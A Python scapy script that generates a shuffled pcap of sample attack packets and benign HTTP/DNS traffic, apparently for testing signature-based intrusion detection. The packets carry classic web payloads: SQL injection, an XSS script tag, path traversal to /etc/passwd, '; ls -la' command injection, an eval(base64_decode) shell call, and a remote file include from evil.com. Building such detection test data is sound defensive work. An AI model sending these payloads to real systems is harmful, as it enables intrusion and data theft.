import re
import random
from scapy.all import IP, TCP, UDP, DNS, DNSQR, Raw, wrpcap

def load_signatures(path):
    sigs = []
    with open(path, "r", encoding="utf8") as f:
        for line in f:
            line_no_comment = line.split('#', 1)[0]
            line = line_no_comment.strip()
            if not line:
                continue
            if "::" in line:
                label, regex = line.split("::", 1)
                label = label.strip()
                regex = regex.strip()
                if label and regex:
                    sigs.append((label, regex))
    return sigs

def create_malicious_packet(label, regex, sport_offset):
    payloads = {
        "label1": b"GET /admin HTTP/1.1\r\nHost: example.com\r\nUser-Agent: Malicious-Client\r\n\r\n",
        "label3": b"\x90\x90\x90\x90\x90\x90\x90\x90\xCC\xCC\xCC\xCC",
        "sql_injection": b"GET /search?id=1' OR 1=1-- HTTP/1.1\r\nHost: example.com\r\n\r\n",
        "xss_script_tag": b"GET /comment?text=<script>alert('XSS')</script> HTTP/1.1\r\nHost: example.com\r\n\r\n",
        "path_traversal": b"GET /../../etc/passwd HTTP/1.1\r\nHost: example.com\r\n\r\n",
        "command_injection_ls": b"GET /ping?host=8.8.8.8; ls -la HTTP/1.1\r\nHost: example.com\r\n\r\n",
        "nikto_scan": b"GET / HTTP/1.1\r\nHost: example.com\r\nUser-Agent: Nikto/2.1.5\r\n\r\n",
        "host_header_ip": b"GET / HTTP/1.1\r\nHost: 192.168.1.100\r\n\r\n",
        "eval_b64": b"GET /shell.php?code=eval(base64_decode('c3lzdGVtKCdscycp')); HTTP/1.1\r\nHost: example.com\r\n\r\n",
        "long_base64": b"GET /data?d=" + b"A" * 80 + b"== HTTP/1.1\r\nHost: example.com\r\n\r\n",
        "url_hex_stream": b"GET /?page=" + b"%41%42%43%44%45%46%47%48%49%50" + b" HTTP/1.1\r\nHost: example.com\r\n\r\n",
        "rfi_http": b"GET /index.php?page=http://evil.com/shell.txt HTTP/1.1\r\nHost: example.com\r\n\r\n",
        "long_string_overflow": b"GET /login?user=" + b"A" * 1024 + b" HTTP/1.1\r\nHost: example.com\r\n\r\n",
    }
    payload = payloads.get(label, b"Raw payload for " + label.encode())
    return IP(src="192.168.1.101", dst="10.0.0.1") / TCP(sport=10000 + sport_offset, dport=80) / Raw(load=payload)

def create_genuine_packets():
    packets = []
    src_ip = "192.168.1.200"
    dst_ip = "10.0.0.2"
    http_get = b"GET /index.html HTTP/1.1\r\nHost: my-safe-site.com\r\nUser-Agent: Mozilla/5.0\r\nAccept: */*\r\n\r\n"
    packets.append(IP(src=src_ip, dst=dst_ip) / TCP(sport=20001, dport=80) / Raw(load=http_get))
    http_post_body = b"user=testuser&pass=password123"
    headers = [
        b"POST /login HTTP/1.1",
        b"Host: my-safe-site.com",
        b"User-Agent: Mozilla/5.0",
        f"Content-Length: {len(http_post_body)}".encode('utf-8'),
        b"Content-Type: application/x-www-form-urlencoded"
    ]
    http_post = b"\r\n".join(headers) + b"\r\n\r\n" + http_post_body
    packets.append(IP(src=src_ip, dst=dst_ip) / TCP(sport=20002, dport=80) / Raw(load=http_post))
    http_get_css = b"GET /style.css HTTP/1.1\r\nHost: my-safe-site.com\r\nUser-Agent: Mozilla/5.0\r\n\r\n"
    packets.append(IP(src=src_ip, dst=dst_ip) / TCP(sport=20003, dport=80) / Raw(load=http_get_css))
    packets.append(IP(dst="8.8.8.8") / UDP(dport=53) / DNS(rd=1, qd=DNSQR(qname="google.com")))
    return packets

def main():
    signature_file = "samples/signatures.txt"
    output_pcap = "demo_malicious.pcap"
    signatures = load_signatures(signature_file)
    if not signatures:
        print("No signatures loaded.")
        return
    print(f"Loaded {len(signatures)} signatures. Crafting malicious packets...")
    malicious_packets = []
    for i, (label, regex) in enumerate(signatures):
        packet = create_malicious_packet(label, regex, i)
        malicious_packets.append(packet)
    print("\nCrafting genuine packets...")
    genuine_packets = create_genuine_packets()
    all_packets = malicious_packets + genuine_packets
    print("\nShuffling all packets...")
    random.shuffle(all_packets)
    print(f"\nWriting {len(all_packets)} total packets to {output_pcap}...")
    wrpcap(output_pcap, all_packets)
    print(f"Done. You can now open '{output_pcap}' in Wireshark.")

if __name__ == "__main__":
    main()